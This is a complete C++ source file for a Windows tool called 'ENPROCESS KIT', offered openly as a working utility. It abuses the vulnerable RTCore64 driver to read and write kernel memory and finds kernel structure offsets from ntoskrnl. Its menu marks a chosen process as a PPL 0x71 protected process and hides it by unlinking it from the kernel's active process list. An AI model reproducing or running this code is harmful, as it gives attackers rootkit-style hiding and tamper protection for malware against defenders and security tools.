#define _CRT_SECURE_NO_WARNINGS
#include <windows.h>
#include <winternl.h>
#include <tlhelp32.h>
#include <Psapi.h>
#include <cstdio>
#include <string>
#include <vector>

#pragma comment(lib, "psapi.lib")

#define IOCTL_RTC_MEMORY_READ  0x80002048
#define IOCTL_RTC_MEMORY_WRITE 0x8000204C

typedef struct _RTC_MEMORY_READ  { BYTE Pad0[8]; UINT64 Address; BYTE Pad1[8]; DWORD Size; DWORD Value; BYTE Pad3[16]; } RTC_MEMORY_READ;
typedef struct _RTC_MEMORY_WRITE { BYTE Pad0[8]; UINT64 Address; BYTE Pad1[8]; DWORD Size; DWORD Value; BYTE Pad3[16]; } RTC_MEMORY_WRITE;

static HANDLE g_hRtc = INVALID_HANDLE_VALUE;

static UINT32 g_offPsInitialSystemProcess = 0;
static UINT16 g_offUniqueProcessId        = 0;
static UINT16 g_offActiveProcessLinks     = 0;
static UINT16 g_offProtection             = 0;
static UINT16 g_offSignatureLevel         = 0;
static UINT16 g_offSectionSignatureLevel  = 0;

// ============================================================
//  RTCore64 primitives
// ============================================================
static BOOL RtcOpen(void) {
    g_hRtc = CreateFileW(L"\\\\.\\RTCore64", GENERIC_READ | GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    return g_hRtc != INVALID_HANDLE_VALUE;
}
static BOOL RtcRead(DWORD sz, UINT64 a, DWORD* o) {
    RTC_MEMORY_READ r{}; r.Address = a; r.Size = sz;
    if (!DeviceIoControl(g_hRtc, IOCTL_RTC_MEMORY_READ, &r, sizeof(r), &r, sizeof(r), NULL, NULL)) return FALSE;
    *o = r.Value; return TRUE;
}
static BOOL RtcWrite(DWORD sz, UINT64 a, DWORD v) {
    RTC_MEMORY_WRITE r{}; r.Address = a; r.Size = sz; r.Value = v;
    return DeviceIoControl(g_hRtc, IOCTL_RTC_MEMORY_WRITE, &r, sizeof(r), &r, sizeof(r), NULL, NULL) != FALSE;
}
static BOOL RtcRead8 (UINT64 a, BYTE*  v) { DWORD t; if (!RtcRead(1, a, &t)) return FALSE; *v = (BYTE)t; return TRUE; }
static BOOL RtcRead32(UINT64 a, DWORD* v) { return RtcRead(4, a, v); }
static BOOL RtcRead64(UINT64 a, UINT64* v) {
    DWORD lo, hi;
    if (!RtcRead32(a, &lo) || !RtcRead32(a + 4, &hi)) return FALSE;
    *v = ((UINT64)hi << 32) | lo; return TRUE;
}
static BOOL RtcWrite8 (UINT64 a, BYTE  v) { return RtcWrite(1, a, v); }
static BOOL RtcWrite64(UINT64 a, UINT64 v) {
    return RtcWrite(4, a, (DWORD)v) && RtcWrite(4, a + 4, (DWORD)(v >> 32));
}

// ============================================================
//  dynamic offset derivation
// ============================================================
static UINT64 GetKernelBase(void) {
    LPVOID d[16]; DWORD cb;
    if (!EnumDeviceDrivers(d, sizeof(d), &cb)) return 0;
    return (UINT64)d[0];
}

static BOOL FindPsInitialSystemProcessOffset(void) {
    HMODULE h = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "PsInitialSystemProcess");
    if (!p) { FreeLibrary(h); return FALSE; }
    g_offPsInitialSystemProcess = (UINT32)((UINT_PTR)p - (UINT_PTR)h);
    FreeLibrary(h);
    return TRUE;
}

static BOOL FindUniqueProcessIdOffset(void) {
    HMODULE h = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "PsGetProcessId");
    if (!p) { FreeLibrary(h); return FALSE; }
    UINT8* instr = (UINT8*)p + 3;
    g_offUniqueProcessId = *(UINT16*)instr;
    FreeLibrary(h);
    return g_offUniqueProcessId > 0 && g_offUniqueProcessId < 0x0FFF;
}

static BOOL FindActiveProcessLinksOffset(void) {
    if (!g_offUniqueProcessId) return FALSE;
    g_offActiveProcessLinks = g_offUniqueProcessId + sizeof(HANDLE);
    return TRUE;
}

static BOOL FindPplOffsetsByPattern(void) {
    HMODULE h = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!h) return FALSE;
    FARPROC p = GetProcAddress(h, "PsSetProcessProtection");
    if (!p) { FreeLibrary(h); return FALSE; }
    UINT8* code = (UINT8*)p;
    int found = 0; UINT16 offs[3] = {0, 0, 0};
    for (int i = 0; i < 512 && found < 3; ++i) {
        if (code[i] == 0x88 && code[i+1] == 0x81) {
            UINT16 off = (UINT16)(code[i+2] | (code[i+3] << 8));
            if (off > 0x100 && off < 0x1000) { offs[found++] = off; i += 5; }
        }
    }
    FreeLibrary(h);
    if (found != 3) return FALSE;
    g_offProtection = offs[0];
    g_offSignatureLevel = offs[1];
    g_offSectionSignatureLevel = offs[2];
    return TRUE;
}

// ============================================================
//  EPROCESS lookup by PID
// ============================================================
static UINT64 GetEprocessByPid(DWORD pid) {
    UINT64 kb = GetKernelBase();
    if (!kb || !g_offPsInitialSystemProcess || !g_offActiveProcessLinks) return 0;
    UINT64 init = 0;
    if (!RtcRead64(kb + g_offPsInitialSystemProcess, &init)) return 0;
    UINT64 head = init + g_offActiveProcessLinks;
    UINT64 first = 0, cur = 0;
    if (!RtcRead64(head, &first)) return 0;
    cur = first; int guard = 0;
    do {
        UINT64 eproc = cur - g_offActiveProcessLinks;
        DWORD p = 0;
        if (!RtcRead32(eproc + g_offUniqueProcessId, &p)) break;
        if (p == pid) return eproc;
        if (!RtcRead64(cur, &cur)) break;
        guard++;
    } while (cur != first && guard < 10000);
    return 0;
}

// ============================================================
//  feature 1 — set PPL 0x71
// ============================================================
static BOOL SetPplFull(UINT64 eproc) {
    if (!eproc || !g_offProtection || !g_offSignatureLevel || !g_offSectionSignatureLevel) return FALSE;
    if (!RtcWrite8(eproc + g_offProtection,            0x71)) return FALSE;
    if (!RtcWrite8(eproc + g_offSignatureLevel,        0x71)) return FALSE;
    if (!RtcWrite8(eproc + g_offSectionSignatureLevel, 0x71)) return FALSE;
    return TRUE;
}

static void ShowPplState(UINT64 eproc) {
    BYTE prot = 0, sig = 0, sec = 0;
    RtcRead8(eproc + g_offProtection,            &prot);
    RtcRead8(eproc + g_offSignatureLevel,        &sig);
    RtcRead8(eproc + g_offSectionSignatureLevel, &sec);
    printf("    Protection               : 0x%02X\n", prot);
    printf("    SignatureLevel           : 0x%02X\n", sig);
    printf("    SectionSignatureLevel    : 0x%02X\n", sec);
    if (prot == 0x71 && sig == 0x71 && sec == 0x71)
        printf("    status                   : PPL 0x71 (PsProtectedSignerWinTcb-Light)\n");
    else if (prot == 0)
        printf("    status                   : unprotected\n");
    else
        printf("    status                   : PPL 0x%02X (other)\n", prot);
}

// ============================================================
//  feature 2 — hide process from ActiveProcessLinks
// ============================================================
static BOOL HideProcessRtc(UINT64 eproc) {
    if (!eproc) return FALSE;
    UINT64 la = eproc + g_offActiveProcessLinks;
    UINT64 f = 0, b = 0;
    if (!RtcRead64(la, &f)) return FALSE;
    if (!RtcRead64(la + 8, &b)) return FALSE;
    if (f == la && b == la) return TRUE;
    if (!RtcWrite64(b, f)) return FALSE;
    if (!RtcWrite64(f + 8, b)) return FALSE;
    if (!RtcWrite64(la, la)) return FALSE;
    if (!RtcWrite64(la + 8, la)) return FALSE;
    return TRUE;
}

static void ShowLinkState(UINT64 eproc) {
    UINT64 la = eproc + g_offActiveProcessLinks;
    UINT64 f = 0, b = 0;
    RtcRead64(la, &f);
    RtcRead64(la + 8, &b);
    printf("    ActiveProcessLinks@      : 0x%llX\n", (unsigned long long)la);
    printf("    Flink                    : 0x%llX\n", (unsigned long long)f);
    printf("    Blink                    : 0x%llX\n", (unsigned long long)b);
    if (f == la && b == la)
        printf("    status                   : UNLINKED (hidden from process list)\n");
    else
        printf("    status                   : linked (visible)\n");
}

// ============================================================
//  process name → PID
// ============================================================
static DWORD FindPidByName(const wchar_t* name) {
    DWORD pid = 0;
    HANDLE snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snap == INVALID_HANDLE_VALUE) return 0;
    PROCESSENTRY32W pe{ sizeof(pe) };
    if (Process32FirstW(snap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, name) == 0) { pid = pe.th32ProcessID; break; }
        } while (Process32NextW(snap, &pe));
    }
    CloseHandle(snap);
    return pid;
}

static void PrintBanner(void) {
    HANDLE hOut = GetStdHandle(STD_OUTPUT_HANDLE);
    CONSOLE_SCREEN_BUFFER_INFO csbi;
    if (GetConsoleScreenBufferInfo(hOut, &csbi))
        SetConsoleTextAttribute(hOut, FOREGROUND_GREEN | FOREGROUND_INTENSITY);

    printf("\n");
    printf("  +--------------------------------------------------+\n");
    printf("  |            E N P R O C E S S   K I T             |\n");
    printf("  |            [ </>  BY  GHOST CORP ]               |\n");
    printf("  +--------------------------------------------------+\n");
    printf("  |   PPL 0x71 set  |  process hide via RTCore64     |\n");
    printf("  +--------------------------------------------------+\n\n");

    if (GetConsoleScreenBufferInfo(hOut, &csbi))
        SetConsoleTextAttribute(hOut, FOREGROUND_RED | FOREGROUND_GREEN | FOREGROUND_BLUE);
}

static void PrintMenu(void) {
    printf("\n  ---- MENU ----\n");
    printf("  [1]  Set PPL 0x71 on target\n");
    printf("  [2]  Hide target from ActiveProcessLinks\n");
    printf("  [3]  Show PPL state\n");
    printf("  [4]  Show ActiveProcessLinks state\n");
    printf("  [5]  Change target PID\n");
    printf("  [q]  Quit\n");
    printf("\n  > ");
}

int wmain() {
    SetConsoleTitleW(L"ENPROCESS KIT — BY GHOST CORP");
    PrintBanner();

    printf("  [*] Opening \\\\.\\RTCore64...\n");
    if (!RtcOpen()) {
        printf("  [!] RTCore64 open failed — is the driver loaded?\n");
        return 1;
    }
    printf("  [+] RTCore64 opened\n\n");

    printf("  [*] Deriving offsets from ntoskrnl.exe...\n");
    if (!FindPsInitialSystemProcessOffset()) { printf("  [!] PsInitialSystemProcess offset failed\n"); return 1; }
    if (!FindUniqueProcessIdOffset())        { printf("  [!] UniqueProcessId offset failed\n"); return 1; }
    if (!FindActiveProcessLinksOffset())     { printf("  [!] ActiveProcessLinks offset failed\n"); return 1; }
    if (!FindPplOffsetsByPattern())          { printf("  [!] PPL offsets pattern scan failed\n"); return 1; }

    printf("  [+] Dynamic offsets:\n");
    printf("      PsInitialSystemProcess = 0x%X\n", g_offPsInitialSystemProcess);
    printf("      UniqueProcessId        = 0x%X\n", g_offUniqueProcessId);
    printf("      ActiveProcessLinks     = 0x%X\n", g_offActiveProcessLinks);
    printf("      Protection             = 0x%X\n", g_offProtection);
    printf("      SignatureLevel         = 0x%X\n", g_offSignatureLevel);
    printf("      SectionSignatureLevel  = 0x%X\n", g_offSectionSignatureLevel);
    printf("      KernelBase             = 0x%llX\n\n", (unsigned long long)GetKernelBase());

    // ---- target selection ----
    char input[260] = { 0 };
    DWORD targetPid = 0;

    printf("  ENTER TARGET PID or process name: ");
    if (!fgets(input, sizeof(input), stdin)) return 1;
    size_t len = strlen(input);
    while (len > 0 && (input[len-1] == '\n' || input[len-1] == '\r')) input[--len] = 0;
    if (len == 0) { printf("  [!] no input\n"); return 1; }

    bool allDigits = true;
    for (size_t i = 0; i < len; i++) if (input[i] < '0' || input[i] > '9') { allDigits = false; break; }

    if (allDigits) {
        targetPid = (DWORD)atoi(input);
    } else {
        wchar_t wname[260] = { 0 };
        MultiByteToWideChar(CP_UTF8, 0, input, -1, wname, 260);
        if (len > 4 && _stricmp(input + len - 4, ".exe") != 0) {
            wcscat_s(wname, 260, L".exe");
        }
        targetPid = FindPidByName(wname);
        if (!targetPid) {
            printf("  [!] process \"%s\" not found\n", input);
            return 1;
        }
    }

    UINT64 eproc = GetEprocessByPid(targetPid);
    if (!eproc) {
        printf("  [!] EPROCESS not found for PID %lu\n", targetPid);
        return 1;
    }

    printf("\n  [+] Target locked:\n");
    printf("      PID          : %lu\n", targetPid);
    printf("      EPROCESS     : 0x%llX\n", (unsigned long long)eproc);

    // ---- interactive menu ----
    char cmd[64];
    while (true) {
        PrintMenu();
        if (!fgets(cmd, sizeof(cmd), stdin)) break;
        char c = cmd[0];

        if (c == 'q' || c == 'Q') break;

        if (c == '1') {
            printf("\n  [*] Setting PPL 0x71 on PID %lu...\n", targetPid);
            if (SetPplFull(eproc)) {
                printf("  [+] PPL 0x71 written\n");
                ShowPplState(eproc);
            } else {
                printf("  [!] SetPplFull failed\n");
            }
        }
        else if (c == '2') {
            printf("\n  [*] Hiding process (unlink ActiveProcessLinks)...\n");
            if (HideProcessRtc(eproc)) {
                printf("  [+] Process unlinked from ActiveProcessLinks\n");
                ShowLinkState(eproc);
            } else {
                printf("  [!] HideProcessRtc failed\n");
            }
        }
        else if (c == '3') {
            printf("\n  [*] PPL state for PID %lu (EPROCESS 0x%llX):\n",
                   targetPid, (unsigned long long)eproc);
            ShowPplState(eproc);
        }
        else if (c == '4') {
            printf("\n  [*] ActiveProcessLinks state for PID %lu (EPROCESS 0x%llX):\n",
                   targetPid, (unsigned long long)eproc);
            ShowLinkState(eproc);
        }
        else if (c == '5') {
            printf("\n  ENTER NEW TARGET PID or process name: ");
            if (!fgets(input, sizeof(input), stdin)) break;
            len = strlen(input);
            while (len > 0 && (input[len-1] == '\n' || input[len-1] == '\r')) input[--len] = 0;

            allDigits = true;
            for (size_t i = 0; i < len; i++) if (input[i] < '0' || input[i] > '9') { allDigits = false; break; }

            if (allDigits) {
                targetPid = (DWORD)atoi(input);
            } else {
                wchar_t wname[260] = { 0 };
                MultiByteToWideChar(CP_UTF8, 0, input, -1, wname, 260);
                if (len > 4 && _stricmp(input + len - 4, ".exe") != 0) wcscat_s(wname, 260, L".exe");
                targetPid = FindPidByName(wname);
            }

            if (!targetPid) { printf("  [!] not found\n"); continue; }
            eproc = GetEprocessByPid(targetPid);
            if (!eproc) { printf("  [!] EPROCESS not found for PID %lu\n", targetPid); continue; }
            printf("  [+] New target: PID %lu  EPROCESS 0x%llX\n", targetPid, (unsigned long long)eproc);
        }
        else {
            printf("  [?] unknown\n");
        }
    }

    printf("\n  [*] Exiting.\n");
    return 0;
}
